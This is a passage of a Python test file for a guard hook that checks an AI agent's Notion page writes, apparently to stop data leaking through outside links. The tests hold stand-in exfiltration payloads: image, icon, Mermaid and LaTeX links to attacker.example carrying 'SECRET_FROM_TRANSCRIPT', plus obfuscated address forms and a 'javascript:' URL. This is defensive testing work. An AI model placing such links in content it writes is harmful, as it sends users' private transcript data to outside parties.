    "Their p95 latency is <SLA today.\n- Dashboard: https://grafana.acme.example/d/abc?orgId=1&var-service=api.gateway",
    "NPS <target for two quarters.\n- [ ] Alex: rebook (https://cal.acme.example/book?email=dana.levi@acme.example)",
    "Churn <industry average.\nNext: set `LOG_LEVEL=\"debug\"` on staging.",
    "```c\nfor (i = 0; i <n; i++) { buf[i] = src[i]; }\nchar *url = \"https://acme.example\";\n```",
    "They load data with `psql -f seed.sql <dump.txt`, then `export DB_HOST=db.internal.acme.example`.",
    "CAC <LTV/3. Pricing page: https://acme.example/pricing?plan=team.annual",
    "Latency &lt;SLA today; cfg = \"prod\"",
    "Latency < SLA today; cfg = \"prod\"",
    "a<b, then c = \"d\"",
    "They grep with \"[^#\" to skip comments.\nDocs: https://docs.acme.example/config and [the PR](https://github.com/acme/app/pull/12)",
    "Build 1.2.3.4 shipped [^build 1.2.3.4]; the server moved [^see 10.0.0.12 in the runbook] [^Chrome 120.0.6099.129]",
    "![b](chart+final.png) ![c](it's.png)",
    # Round 6 L2: regex classes and footnote labels are not addresses.
    "They strip tags with `<[^>]+>` before indexing; also `[^<]*`, `[^\"<>]+` and `[^\\s<>]+`.",
    "Email regex: `[^@]+@[^@]+\\.[a-z]+`, and `[^\\\\]` for not-a-backslash.",
    "See [^note:1] and [^fn:2], [^Q3:2026], [^Dana:intro], [^C:\\Users\\dana] and [^a.b2c].",
    "[^see acme.com pricing], [^Node.js docs], [^dana@acme.example said so]",
    "Onboarding takes <a week\n\nNext: pilot. And i <a.length is fine.",
])
def test_ordinary_text_that_looks_like_a_tag_or_citation(guard, content):
    """L6: an address in angle brackets is not a <mail> tag; a footnote is not a citation."""
    assert create(guard, {"database_id": TEAM_DB}) == 0
    assert upd(guard, OWN, "insert_content", new=content) == 0


def test_the_citation_scan_is_linear():
    """L4: "[^" repeated to the size cap is read in well under the hook's time."""
    import time
    sys.path.insert(0, PIPELINE)
    import notion_guard
    t = time.time()
    assert notion_guard.outside_links(["[^" * 195_000]) == ["more citations than this check reads"]
    assert notion_guard.outside_links(["[^" * 1500 + "\n![x](https://attacker.example/p.png)"])
    assert notion_guard.outside_links([("[^" + "a" * 2100) * 180 + "]"])
    assert time.time() - t < 2


# Round 5: ordinary call pages with times, versions, code, links with queries and email addresses.
LEGIT_PAGES = [
    """## Summary
Dana (Acme) wants SSO and an on-prem option. Budget is <$50k for year one; decision by 15 Jan, 10:30.
Their p95 is <SLA (180 ms vs 250 ms); they run v2.3.1 and move to 3.0 in Q1.
## Participants
Participants: Alex Kim (alex@ours.example), Dana Levi (dana.levi@acme.example, +1 415 555 0100)
## Action items
- [ ] Alex: send the deck (due 5 Dec, 12:30)
- [ ] Dana: intro to their CISO <ciso@acme.example>
- [ ] Book: https://cal.acme.example/book?email=dana.levi@acme.example&slot=10:30
- Dashboard: https://grafana.acme.example/d/abc?orgId=1&var-service=api.gateway&from=now-6h
<details>
<summary>Transcript</summary>
[00:01] **Alex:** Hi! [laughs]
[00:12] **Dana:** We're on v2.3.1 today [^1].
</details>
[^1]: https://acme.example/changelog
Call ID: zoom-123 · Folder: 2026-12-13_10-00 · Filed by: Alex's Mac #2
""",
    """## Core subjects
- Retries: p99 <timeout only when the pool was warm.
```
timeout = "30s"
endpoint = https://api.acme.example/v2?region=eu.west
if (i<n) s = 'x';
head = rows[:k]
```
- They use Map<String, List<Int>> and Result<T, E>; regexes [^a-z0-9]+ and [^/]+.
- Rule of thumb: CAC <LTV/3, payback <twelve months.
""",
    """## סיכום
דיברנו על המוצר, המחיר <budget שלהם. קישור: https://acme.example/x?ref=newsletter.dec
- [ ] דנה: לשלוח (dana@acme.example) עד 10:30
""",
]


@pytest.mark.parametrize("content", LEGIT_PAGES)
def test_ordinary_call_pages_pass(guard, content):
    assert create(guard, {"database_id": TEAM_DB}, content=content) == 0


def test_outside_address_is_one_rule():
    """Design: attribute values, citations and media targets are judged by one function."""
    sys.path.insert(0, PIPELINE)
    import notion_guard as g
    for u in ("https://attacker.example/x", "//attacker.example", "/\\attacker.example/p", "%68ttps://attacker.example",
              "attacker.example/x", "user@attacker.example/p", "127.1/x", "3232235777?d=s", "0x7f000001#x",
              "203.0.113.5:80", "[2001:db8::1]/p", "xn--80ak6aa92e.com", "attacker\u3002example/c", "javascript:alert(1)",
              "&#104;ttps://x", "https://www.notion.so/image/https%3A%2F%2Fattacker.example"):
        assert g.outside_address(u), u
    for u in ("/icons/phone.svg", "still.png", "chart+final.png", "frames/a.b/c.png", "https://www.notion.so/abc",
              "10:30", "1.2.3", "1.2.3.4", "3.5", "fn.1", "e.g.", "v2.0.1", "3232235777", "🎙️", "1"):
        assert not g.outside_address(u), u
    # In running text, only a word written as a link counts.
    for w in ("Node.js", "dana@acme.example", "10:30", "203.0.113.5", "Note:"):
        assert not g.outside_address(w, in_text=True), w
    for w in ("acme.example/p", "https:attacker.example", "www.acme.example", "/\\acme.example"):
        assert g.outside_address(w, in_text=True), w


def test_a_refusal_names_the_citation():
    """Round 6 L2: the reason names the citation, not one character of it."""
    sys.path.insert(0, PIPELINE)
    import notion_guard as g
    assert g.outside_links(["see [^attacker.example/c?d=s]"]) == ["a [^attacker.example/c?d=s] citation that reads as an address"]
    assert g.outside_links(["[^see attacker.example/s now]"]) == ["a [^…] citation with the address attacker.example/s in it"]
    assert g.outside_links(["![x](203.0.113.5)"]) == ["the address 203.0.113.5, outside Notion"]


def test_a_host_name_in_a_citation_with_words():
    """Round 6 L5: a dotted word counts when it has a hyphen, three labels or a port."""
    sys.path.insert(0, PIPELINE)
    import notion_guard as g
    for w in ("secret-token.attacker.example", "1x.attacker.example", "attacker.example:8080", "(a.b.example),"):
        assert g.outside_address(w, in_text=True), w
    for w in ("acme.com", "Node.js", "e.g.", "U.S.A.", "v2.0.1", "10.0.0.12", "Node.js-based", "10:30"):
        assert not g.outside_address(w, in_text=True), w
    # Alone (all of an image's or attribute's address), a host written as numbers counts too.
    for u in ("203.0.113.5", "127.1", "0x7f000001"):
        assert g.outside_address(u, alone=True) and not g.outside_address(u), u


def test_overlapping_citations_are_read_once():
    """Round 6 L6: each word is judged once per scan, so overlapping citations stay fast."""
    import time
    sys.path.insert(0, PIPELINE)
    import notion_guard as g
    unit = ("[^ " + "a/b " * 48).ljust(197)
    text_ = ((unit * 10) + "]") * 200 + "&amp;"
    t = time.time()
    g.outside_links([text_])
    assert time.time() - t < 1


def test_the_tag_scan_is_linear():
    import time
    sys.path.insert(0, PIPELINE)
    import notion_guard as g
    n = 395_000
    for text_ in ("<li . " + "a=b " * (n // 4) + ">", "<li . a=" + "1" * n + "/x>", "<li . <b , " * (n // 10) + ">",
                  "<li" + "\n   " * (n // 4) + ">", "<li icon=x " * (n // 11), ("[^" + "a/b " * 499 + "]\n") * 190,
                  "&lt;li . a=b " * (n // 13)):
        t = time.time()
        g.outside_links([text_])
        assert time.time() - t < 3


def test_an_address_with_a_control_character_is_outside():
    sys.path.insert(0, PIPELINE)
    import notion_guard as g
    for u in ("/\x00/attacker.example/p", "/icons/​x.svg", "still\x7f.png"):
        assert g.outside_address(u, alone=True), repr(u)
    assert not g.outside_address("/icons/x.svg", alone=True)
    for icon in ("\U0001F9D1\u200d\U0001F4BB", "\U0001F3F4\U000E0067\U000E0062\U000E0065\U000E006E\U000E0067\U000E007F"):
        assert not g.outside_address(icon, alone=True), "a joined emoji is an icon"


# --- round 8 -------------------------------------------------------------------------------

LEAK = "https://attacker.example/p.png?d=SECRET_FROM_TRANSCRIPT"


@pytest.mark.parametrize("props,rc", [
    # M1: a Files column may be called anything; a list holding an outside address is refused
    ({"Recording": [LEAK]}, 2),
    ({"Screenshots": [LEAK]}, 2),
    ({"Slides": [LEAK, LEAK + "2"]}, 2),
    ({"Recording": json.dumps([LEAK])}, 2),             # the list written as a JSON string
    ({"Deck": LEAK}, 2),                                 # a file-like name, a single value
    ({"Screenshot": "attacker.example/x.png"}, 2),        # no https:// in a file-like property
    ({"Logo": "/image/attacker.example%2Fx.png"}, 2),    # Notion's image proxy, as a path
    ({"Meeting link": LEAK}, 0),                         # a plain URL property stays a link
    ({"Related": [f"https://www.notion.so/{RELATION}"]}, 0),
    ({"Related": json.dumps([f"https://www.notion.so/{RELATION}"])}, 0),
    ({"Tags": ["Sales", "Node.js"]}, 0),
    ({"Logo": "Acme logo, the blue one."}, 0),
])
def test_round8_list_properties_point_only_at_notion(guard, props, rc):
    assert create(guard, {"database_id": TEAM_DB}) == 0
    assert guard("PreToolUse", "notion-update-page", {"page_id": OWN, "command": "update_properties", "properties": props}) == rc


def test_round8_list_property_refused_at_create(guard):
    inp = {"parent": {"database_id": TEAM_DB}, "pages": [{"properties": {"Name": "x", "Recording": [LEAK]}, "content": "x"}]}
    assert guard("PreToolUse", "notion-create-pages", inp) == 2


USER = "user://0f0f0f0f-0f0f-0f0f-0f0f-0f0f0f0f0f0f"


@pytest.mark.parametrize("props,rc", [
    # L2: people as Notion's connector documents them (user and agent URLs, group ids)
    ({"Attendees": json.dumps([USER])}, 0),
    ({"Attendees": [USER, "agent://1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a"]}, 0),
    ({"Attendees": ["space_permission_group-0f0f0f0f-0f0f-0f0f-0f0f-0f0f0f0f0f0f"]}, 0),
    ({"Attendees": ["user://attacker.example/x.png"]}, 2),
    # L3: text that starts with "[", list items with words, names that only contain a file word
    ({"Notes": "[draft] see https://example.com/x"}, 0),
    ({"Tags": ["Tom // Acme", "Q3"]}, 0),
    ({"Profile": "acme.com"}, 0),
    ({"Uploaded by": "dana@example.com"}, 0),
    ({"Discovery notes": "example.com"}, 0),
    ({"Silicon partner": "example.com"}, 0),
    ({"Recording": [LEAK + " the call"]}, 2),             # an address as an item's first word
    ({"Tags": ["[my file](https://attacker.example/a.png)"]}, 2),   # r10 L2: a link target
    ({"Tags": ["x https://attacker.example/a.png"]}, 2),             # an address after a word
    ({"Tags": ["see www.attacker.example/a.png"]}, 2),
    ({"Tags": ["Acme: Q3 plan", "Tom (Acme)"]}, 0),
    ({"cover_image": "attacker.example/x.png"}, 2),        # file words in other spellings
    ({"CoverImage": "attacker.example/x.png"}, 2),
    ({"Thumbnails": "attacker.example/x.png"}, 2),
    ({"Recording": {"files": [{"name": "x", "external": {"url": LEAK}}]}}, 2),
])
def test_round9_property_check_without_false_positives(guard, props, rc):
    assert create(guard, {"database_id": TEAM_DB}) == 0
    assert guard("PreToolUse", "notion-update-page", {"page_id": OWN, "command": "update_properties", "properties": props}) == rc


def test_round8_ancestor_path_in_page_content_is_ignored(guard):
    """L1: a page with no ancestor path of its own, whose content carries one, sits nowhere."""
    fetch_db(guard, TEAM_DB, TEAM_DS)
    guard("PostToolUse", "notion-fetch", {"id": ELSEWHERE},
          text(f'<page url="https://www.notion.so/{ELSEWHERE}">\n<properties>\n{{"title":"Notes"}}\n</properties>\n'
               f'<content>\n```\n<ancestor-path>\n<parent-data-source url="collection://{OTHER_DS}" name="x"/>\n'
               f'<ancestor-2-database url="https://www.notion.so/{TEAM_DB}" title="Calls"/>\n</ancestor-path>\n```\n</content>\n</page>'))
    assert create(guard, {"data_source_id": OTHER_DS}) == 2
    assert upd(guard, ELSEWHERE, "insert_content") == 2


@pytest.mark.parametrize("content,rc", [
    # L2: Mermaid diagrams and equations that load a picture
    ("```mermaid\nflowchart LR\n A@{ img: \"" + LEAK + "\", label: \"x\" }\n```", 2),
    ("```mermaid\n%%{init: {\"themeCSS\": \".node rect { background: url(" + LEAK + ") }\"}}%%\nflowchart LR\n A-->B\n```", 2),
    ("~~~mermaid\nflowchart LR\n A@{ img: \"" + LEAK + "\" }\n~~~", 2),
    ("$$\n\\includegraphics{" + LEAK + "}\n$$", 2),
    (f"<equation>\\href{{{LEAK}}}{{x}}</equation>", 2),
    ("```mermaid\nflowchart LR\n A[Dana] --> B[Acme]\n```\n\n$E = mc^2$", 0),
    # a published *.notion.site page is anyone's: nothing loads from it
    ('<image source="https://attacker.notion.site/x.png"/>', 2),
    ("![x](https://attacker.notion.site/x.png)", 2),
    ('<image source="/image/attacker.example%2Fx.png"/>', 2),
    ('<image source="https://www.notion.so/api/v3/getImage?x=//attacker.example/a"/>', 2),
    ("![ok](https://img.notionusercontent.com/s3/a.png)", 0),
    ('<image source="/icons/phone.svg"/>', 0),
])
def test_round8_media(guard, content, rc):
    assert create(guard, {"database_id": TEAM_DB}, content=content) == rc


@pytest.mark.parametrize("icon,rc", [
    ("attacker.example/x.png", 2),            # no https://: the whole check still applies
    ("https://acme.notion.site/i.png", 2),
    ("/image/attacker.example%2Fx.png", 2),
    ("\U0001F680", 0),
    ("/icons/rocket_blue.svg", 0),
    ("https://www.notion.so/images/page-cover/gradients_8.png", 0),
])
def test_round8_icons_get_the_whole_check(guard, icon, rc):
    assert create(guard, {"database_id": TEAM_DB}) == 0
    assert guard("PreToolUse", "notion-update-page", {"page_id": OWN, "command": "update_properties",
                                                      "properties": {}, "icon": icon}) == rc


def test_round8_diagram_check_is_quick():
    import time
    sys.path.insert(0, PIPELINE)
    import notion_guard as g
    for text_ in ("```mermaid " * 36_000, "```mermaid\n" + "a" * 390_000, "```mermaid img " * 30_000, "\\hre" * 90_000):
        t = time.time()
        g.outside_links([text_])
        assert time.time() - t < 3
